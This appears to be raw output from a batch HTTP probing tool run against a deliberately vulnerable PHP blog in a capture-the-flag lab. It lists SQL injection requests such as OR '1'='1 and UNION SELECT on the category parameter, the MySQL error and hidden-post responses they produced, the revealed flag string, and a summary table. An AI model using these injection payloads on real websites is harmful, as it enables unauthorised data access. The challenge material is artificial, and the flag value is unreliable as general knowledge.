<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    Error in query: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Secret'' ORDER BY created_at DESC' at line 1

Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     Error in query: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Secret'' ORDER BY created_at DESC' at line 1


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     Error in query: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Secret'' ORDER BY created_at DESC' at line 1


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  39 | <option value='Secret' >Secret</option>        </select>
  40 |     </form>
  41 | 
  42 >     Error in query: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''Secret'' ORDER BY created_at DESC' at line 1
                                                                                                                                                                    ^~~~~~~                                    


--- Request #9 ---
Path: /?category=Secret%27%20OR%20%271%27=%271
Status: 200
Size: 6352 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 6352


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <div class='post'>
                    <h2>The Magic of Morning Dew</h2>
                    <p>Category: Nature</p>
                    <img src='images/morning-dew.jpg' alt='The Magic of Morning Dew' style='width:200px;height:200px;'/>
                    <p>Experience the serene beauty of morning dew as it glistens on the fresh green leaves, transforming the ordinary garden into a sparkling jewel under the sunrise....</p>
                </div><div class='post'>
                    <h2>Sunset Serenades</h2>
                    <p>Category: Nature</p>
                    <img src='images/sunset.jpg' alt='Sunset Serenades' style='width:200px;height:200px;'/>
                    <p>As the sun sets, the sky turns a palette of deep oranges, fiery reds, and calming purples, offering a perfect backdrop for an evening under the stars....</p>
                </div><div class='post'>
                    <h2>Forest Whisperings</h2>
                    <p>Category: Nature</p>
                    <img src='images/forest.jpg' alt='Forest Whisperings' style='width:200px;height:200px;'/>
                    <p>Walking through the forest, one can hear the whispers of ancient trees, rustling leaves telling tales of old in the crisp, clean air....</p>
                </div><div class='post'>
                    <h2>Decoding Tech Trends</h2>
                    <p>Category: Tech</p>
                    <img src='images/tech-trends.jpg' alt='Decoding Tech Trends' style='width:200px;height:200px;'/>
                    <p>An analysis of emerging technology trends that will shape our future, from AI advancements to the rise of quantum computing....</p>
                </div><div class='post'>
                    <h2>Smartphone Evolution</h2>
                    <p>Category: Tech</p>
                    <img src='images/smartphones.jpg' alt='Smartphone Evolution' style='width:200px;height:200px;'/>
                    <p>A look back at the evolution of smartphones over the past decade, highlighting key innovations that have transformed how we communicate....</p>
                </div><div class='post'>
                    <h2>The Future of Robotics</h2>
                    <p>Category: Tech</p>
                    <img src='images/robotics.jpg' alt='The Future of Robotics' style='width:200px;height:200px;'/>
                    <p>Exploring the potential impacts of robotics in various industries, and how 
... (truncated)

Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <div class='post'>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <div class='post'>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  70 |                     <img src='images/robotics.jpg' alt='The Future of Robotics' style='width:200px;height:200px;'/>
  71 |                     <p>Exploring the potential impacts of robotics in various industries, and how they are set to revolutionize efficiency and productivity....</p>
  72 |                 </div><div class='post'>
  73 >                     <h2>Mediterranean Diet Secrets</h2>
                                                   ^~~~~~~    
  74 |                     <p>Category: Cooking</p>
  75 |                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
  76 |                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  72 |                 </div><div class='post'>
  73 |                     <h2>Mediterranean Diet Secrets</h2>
  74 |                     <p>Category: Cooking</p>
  75 >                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
                                                                                             ^~~~~~~                                    
  76 |                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>
  77 |                 </div><div class='post'>
  78 |                     <h2>The Art of French Baking</h2>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  73 |                     <h2>Mediterranean Diet Secrets</h2>
  74 |                     <p>Category: Cooking</p>
  75 |                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
  76 >                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>
                                                    ^~~~~~~                                                                                         
  77 |                 </div><div class='post'>
  78 |                     <h2>The Art of French Baking</h2>
  79 |                     <p>Category: Cooking</p>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  96 |                     <p>Discover the transformative power of yoga on your body and mind, featuring success stories and tips for beginners....</p>
  97 |                 </div><div class='post'>
  98 |                     <h2>SECRET POST</h2>
  99 >                     <p>Category: Secret</p>
                                         ^~~~~~~  
 100 |                     <img src='images/' alt='SECRET POST' style='width:200px;height:200px;'/>
 101 |                     <p><FLAG>flag{7b228415-018a-4446-ad84-66153396e7c6}</FLAG>...</p>
 102 |                 </div></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  98 |                     <h2>SECRET POST</h2>
  99 |                     <p>Category: Secret</p>
 100 |                     <img src='images/' alt='SECRET POST' style='width:200px;height:200px;'/>
 101 >                     <p><FLAG>flag{7b228415-018a-4446-ad84-66153396e7c6}</FLAG>...</p>
                                     ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~            
 102 |                 </div></div>
 103 | </body>
 104 | </html>


--- Request #11 ---
Path: /?category=Secret%27%20UNION%20SELECT%201,2,3--%20-
Status: 200
Size: 1547 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1547


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    Error in query: The used SELECT statements have a different number of columns

Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     Error in query: The used SELECT statements have a different number of columns


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     Error in query: The used SELECT statements have a different number of columns


--- Request #10 ---
Path: /?category=secret%27%20OR%201=1--%20-
Status: 200
Size: 6352 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 6352


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <div class='post'>
                    <h2>The Magic of Morning Dew</h2>
                    <p>Category: Nature</p>
                    <img src='images/morning-dew.jpg' alt='The Magic of Morning Dew' style='width:200px;height:200px;'/>
                    <p>Experience the serene beauty of morning dew as it glistens on the fresh green leaves, transforming the ordinary garden into a sparkling jewel under the sunrise....</p>
                </div><div class='post'>
                    <h2>Sunset Serenades</h2>
                    <p>Category: Nature</p>
                    <img src='images/sunset.jpg' alt='Sunset Serenades' style='width:200px;height:200px;'/>
                    <p>As the sun sets, the sky turns a palette of deep oranges, fiery reds, and calming purples, offering a perfect backdrop for an evening under the stars....</p>
                </div><div class='post'>
                    <h2>Forest Whisperings</h2>
                    <p>Category: Nature</p>
                    <img src='images/forest.jpg' alt='Forest Whisperings' style='width:200px;height:200px;'/>
                    <p>Walking through the forest, one can hear the whispers of ancient trees, rustling leaves telling tales of old in the crisp, clean air....</p>
                </div><div class='post'>
                    <h2>Decoding Tech Trends</h2>
                    <p>Category: Tech</p>
                    <img src='images/tech-trends.jpg' alt='Decoding Tech Trends' style='width:200px;height:200px;'/>
                    <p>An analysis of emerging technology trends that will shape our future, from AI advancements to the rise of quantum computing....</p>
                </div><div class='post'>
                    <h2>Smartphone Evolution</h2>
                    <p>Category: Tech</p>
                    <img src='images/smartphones.jpg' alt='Smartphone Evolution' style='width:200px;height:200px;'/>
                    <p>A look back at the evolution of smartphones over the past decade, highlighting key innovations that have transformed how we communicate....</p>
                </div><div class='post'>
                    <h2>The Future of Robotics</h2>
                    <p>Category: Tech</p>
                    <img src='images/robotics.jpg' alt='The Future of Robotics' style='width:200px;height:200px;'/>
                    <p>Exploring the potential impacts of robotics in various industries, and how 
... (truncated)

Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <div class='post'>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <div class='post'>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  70 |                     <img src='images/robotics.jpg' alt='The Future of Robotics' style='width:200px;height:200px;'/>
  71 |                     <p>Exploring the potential impacts of robotics in various industries, and how they are set to revolutionize efficiency and productivity....</p>
  72 |                 </div><div class='post'>
  73 >                     <h2>Mediterranean Diet Secrets</h2>
                                                   ^~~~~~~    
  74 |                     <p>Category: Cooking</p>
  75 |                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
  76 |                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  72 |                 </div><div class='post'>
  73 |                     <h2>Mediterranean Diet Secrets</h2>
  74 |                     <p>Category: Cooking</p>
  75 >                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
                                                                                             ^~~~~~~                                    
  76 |                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>
  77 |                 </div><div class='post'>
  78 |                     <h2>The Art of French Baking</h2>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  73 |                     <h2>Mediterranean Diet Secrets</h2>
  74 |                     <p>Category: Cooking</p>
  75 |                     <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
  76 >                     <p>Unlock the longevity secrets of the Mediterranean diet and discover recipes that combine both taste and health....</p>
                                                    ^~~~~~~                                                                                         
  77 |                 </div><div class='post'>
  78 |                     <h2>The Art of French Baking</h2>
  79 |                     <p>Category: Cooking</p>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  96 |                     <p>Discover the transformative power of yoga on your body and mind, featuring success stories and tips for beginners....</p>
  97 |                 </div><div class='post'>
  98 |                     <h2>SECRET POST</h2>
  99 >                     <p>Category: Secret</p>
                                         ^~~~~~~  
 100 |                     <img src='images/' alt='SECRET POST' style='width:200px;height:200px;'/>
 101 |                     <p><FLAG>flag{7b228415-018a-4446-ad84-66153396e7c6}</FLAG>...</p>
 102 |                 </div></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  98 |                     <h2>SECRET POST</h2>
  99 |                     <p>Category: Secret</p>
 100 |                     <img src='images/' alt='SECRET POST' style='width:200px;height:200px;'/>
 101 >                     <p><FLAG>flag{7b228415-018a-4446-ad84-66153396e7c6}</FLAG>...</p>
                                     ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~            
 102 |                 </div></div>
 103 | </body>
 104 | </html>


--- Request #12 ---
Path: /?category=secret%25
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                       ^~~~~~~                                 
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                                ^~~~~~~                        
  40 |     </form>
  41 | 
  42 |     <p>No posts found.</p></div>


--- Request #14 ---
Path: /?category=*
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Mon, 14 Dec 2026 04:26:32 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


Regexp Match [[Ff][Ll][Aa][Gg]\{[^}]*\}|[Ss]ecret|flag]:
  36 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  37 | <option value='Health' >Health</option><br />
  38 | <b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
  39 > <option value='Secret' >Secret</option>        </select>
                 
... (output truncated at 50000 bytes, see full results in saved file)
[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /?category=SECRET%00                               200      1515      
[info] 3      /?category=Secret%20                               200      1515      
[info] 1      /?category=SeCrEt                                  200      1515      
[info] 4      /?category=%20Secret                               200      1515      
[info] 5      /?category[]=Secret                                200      1623      
[info] 6      /?category[]=secret&category[]=Secret              200      1623      
[info] 7      /?category=sEcReT                                  200      1515      
[info] 8      /?category=Secret%27                               200      1666      
[info] 9      /?category=Secret%27%20OR%20%271%27=%271           200      6352      
[info] 11     /?category=Secret%27%20UNION%20SELECT%201,2,3...   200      1547      
[info] 10     /?category=secret%27%20OR%201=1--%20-              200      6352      
[info] 12     /?category=secret%25                               200      1515      
[info] 14     /?category=*                                       200      1515      
[info] 13     /?category=Secret&Category=secret                  200      5630      
[info] 15     /?category=%                                       200      1515      
[info] 16     /?category=all                                     200      1515      
[info] 17     /?category=1%27%20or%20%271%27%3D%271              200      6352      
[info] 19     /?id=secret                                        200      5630      
[info] 18     /?id=1                                             200      5630      
[info] 20     /?page=secret                                      200      5630      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
